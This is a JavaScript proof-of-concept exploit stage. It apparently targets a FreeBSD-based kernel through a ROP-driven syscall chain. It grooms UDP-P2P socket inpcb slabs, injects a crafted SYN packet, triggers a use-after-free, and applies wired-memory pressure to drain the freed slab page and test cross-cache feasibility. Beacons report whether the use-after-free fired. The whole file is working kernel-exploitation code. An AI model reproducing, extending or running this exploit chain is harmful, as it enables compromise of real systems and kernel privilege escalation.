// S1 cross-cache drain test (uses the doubled ROP budget 0x7c00; no child thread needed).
// Proper FULL-SLAB grooming so L1's udpp2p_inpcb slab page is actually drainable:
//   drain allocbucket (ND, kept open on EARLIER slabs) -> groom batch (L1 + NG-1 siblings) lands contiguous
//   on FRESH slabs -> inject SYN (sc+0x98 = L1 inpcb) -> free the WHOLE batch (L1 + siblings) so L1's slab
//   page is fully free -> [NP>0] ~1.15GB wired pressure: vm_lowmem -> keg_drain returns the page to VM AND
//   the ongoing mmap+mlock grabs it -> reclaim NR udpp2p sockets.
// recv2 FIRED  (NP=0 baseline) = L1's page stayed in the keg, reclaim got L1's slot (live inpcb) -> SYN-ACK.
// recv2 silent (NP=9 pressure) = L1's page drained to VM + grabbed -> same-zone reclaim can't get L1.
// A clean FIRED(NP=0) -> silent(NP=9) flip, same grooming, == keg_drain reached == cross-cache feasible.
// Toggle NP: 0 = baseline, 9 = 1.15GB pressure. Beacons: S1X. udpp2p inpcb zone=0x1d8 (kernel-verified).

const P = 0x5000, S = 0x1234, Q = 0x6001, P2PUDP = 3658;
const ND = 10;                 // drain allocbucket (kept open, earlier slabs) -> groom lands on fresh contiguous slabs
const NG = 40;                 // groom batch incl L1; >34/slab so L1's slab is fully inside the batch -> drainable
const NR = 40;                 // reclaim probes
const NP = 0;                  // 0 = baseline; 9 = 9*128MB = 1.15GB wired pressure (TOGGLE and re-run to compare)
const EPOCH_NS = 150000000;
const PCHUNK = 0x8000000n;     // 128 MB pressure chunk
const SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_LISTEN = 0x6a, SYS_CLOSE = 0x6;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_GETPID = 0x14;
const SYS_MMAP = 0x1dd, SYS_MLOCK = 0xcb;
const DGRAM = 2, MSG_DONTWAIT = 0x80, P2P = 10;
const MC_MAP = MAP_PRIVATE | MAP_ANONYMOUS, MC_NOFD = 0xffffffffffffffffn;

function sc(id, a = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: a }; }
function sin(port) {
  const s = malloc(16);
  write8(s, 16); write8(s + 1, AF_INET); write8(s + 2, (port >> 8) & 0xff); write8(s + 3, port & 0xff);
  write8(s + 4, 0x7f); write8(s + 7, 1); return s;
}
function injbuf() {
  const b = [0xff, 0x87, (S >> 8) & 0xff, S & 0xff, (P >> 8) & 0xff, P & 0xff,
    0x11, 0x11, 0x11, 0x11, 0, 0, 0, 0, 0x50, 0x02, 0xff, 0xff, 0, 0, 0, 0];
  const p = malloc(b.length); for (let i = 0; i < b.length; i++) write8(p + i, b[i]); return { p, len: b.length };
}

let st = null;

function poc_run() {
  const bk = native_context.stage.backing;
  const sinP = sin(P), sinQ = sin(Q), sinU = sin(P2PUDP), inj = injbuf();
  const calls = []; let slot = 1; const push = (c) => { calls.push(c); return slot++; };
  const ts = (ns) => { const t = malloc(16); write64(t, 0); write64(t + 8, ns); return t; };

  const u = sc(SYS_SOCKET, [AF_INET, DGRAM, 0]); u.socket = true; push(u);
  const ubind = sc(SYS_BIND, [0, sinQ, 16]);
  const rb1 = malloc(64), rb2 = malloc(64);
  const inj1 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const inj2 = sc(SYS_SENDTO, [0, inj.p, inj.len, 0, sinU, 16]);
  const rcv1 = sc(SYS_RECVFROM, [0, rb1, 64, MSG_DONTWAIT, 0, 0]);
  const rcv2 = sc(SYS_RECVFROM, [0, rb2, 64, MSG_DONTWAIT, 0, 0]);
  u.forward = [{ to: ubind, arg: 0 }, { to: inj1, arg: 0 }, { to: rcv1, arg: 0 }, { to: inj2, arg: 0 }, { to: rcv2, arg: 0 }];
  push(ubind);

  for (let i = 0; i < ND; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));   // drain allocbucket (kept open, earlier slabs)

  // L1 listener (groom[0]) + NG-1 sibling grooms, contiguous on fresh slabs
  const l1 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l1);
  const l1bind = sc(SYS_BIND, [0, sinP, 16]); const l1lis = sc(SYS_LISTEN, [0, 1]);
  const l1close = sc(SYS_CLOSE, [0]);
  l1.forward = [{ to: l1bind, arg: 0 }, { to: l1lis, arg: 0 }, { to: l1close, arg: 0 }];
  push(l1bind); push(l1lis);
  const grooms = [];
  for (let i = 0; i < NG - 1; i++) { const g = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(g); grooms.push(g); }

  const sl_i1 = push(inj1); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r1 = push(rcv1);

  // free the WHOLE groom batch (L1 + siblings) -> L1's slab page fully free (drainable)
  const sl_cl = push(l1close);
  for (const g of grooms) { const c = sc(SYS_CLOSE, [0]); g.forward = [{ to: c, arg: 0 }]; push(c); }

  // PRESSURE (toggle): ~1.15GB wired -> vm_lowmem -> keg_drain drains L1's page to VM + mmap grabs it
  const mlok = [];
  for (let i = 0; i < NP; i++) {
    const mm = sc(SYS_MMAP, [0, PCHUNK, 3, MC_MAP, MC_NOFD, 0]);
    const ml = sc(SYS_MLOCK, [0, PCHUNK]);
    mm.forward = [{ to: ml, arg: 0 }];
    push(mm); mlok.push(push(ml));
  }
  const tbig = malloc(16); write64(tbig, 2n); write64(tbig + 8, 0n);   // always 2 s: isolate pressure from wait
  push(sc(SYS_NANOSLEEP, [tbig, 0]));   // 2 s under pressure: let the pagedaemon wake and fire vm_lowmem

  for (let i = 0; i < NR; i++) push(sc(SYS_SOCKET, [AF_INET, P2P, 0]));   // reclaim

  const l2 = sc(SYS_SOCKET, [AF_INET, P2P, 0]); push(l2);
  const l2bind = sc(SYS_BIND, [0, sinP, 16]); const l2lis = sc(SYS_LISTEN, [0, 1]);
  l2.forward = [{ to: l2bind, arg: 0 }, { to: l2lis, arg: 0 }];
  const sl_l2b = push(l2bind); push(l2lis);
  const sl_i2 = push(inj2); push(sc(SYS_NANOSLEEP, [ts(20000000), 0])); const sl_r2 = push(rcv2);
  const sl_live = push(sc(SYS_GETPID, []));

  st = { sl_i1, sl_r1, sl_cl, sl_l2b, sl_i2, sl_r2, sl_live, mlok, rb1: rb1 - bk, rb2: rb2 - bk };
  return calls;
}

function R(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function H(off, n) { let s = ''; for (let i = 0; i < n; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0'); return s; }

function poc_main() {
  if (!st) { beacon('S1X', 'state missing'); flush_beacons(); return; }
  const r1 = R(st.sl_r1), r2 = R(st.sl_r2);
  let ok = 0, fail = 0; for (const s of st.mlok) { (R(s) === 0 ? ok++ : fail++); }
  beacon('S1X', `NP=${NP} ND=${ND} NG=${NG} NR=${NR} mlock_ok=${ok}/${NP} recv1=${r1} close=${R(st.sl_cl)} l2bind=${R(st.sl_l2b)}`);
  flush_beacons();
  beacon('S1X', `inject2=${R(st.sl_i2)} recv2=${r2} ${r2 > 0 ? H(st.rb2, Math.min(r2, 16)) : ''} LIVE=${R(st.sl_live)}`);
  flush_beacons();
  beacon('S1X', `VERDICT NP=${NP} path=${r1 > 0 ? 'OK' : 'NO-BASELINE'} UAF=${r2 > 0 ? 'FIRED' : 'silent'} ${NP === 0 ? '(baseline: FIRED expected)' : '(pressure: silent => page drained => cross-cache feasible)'}`);
  flush_beacons();
}
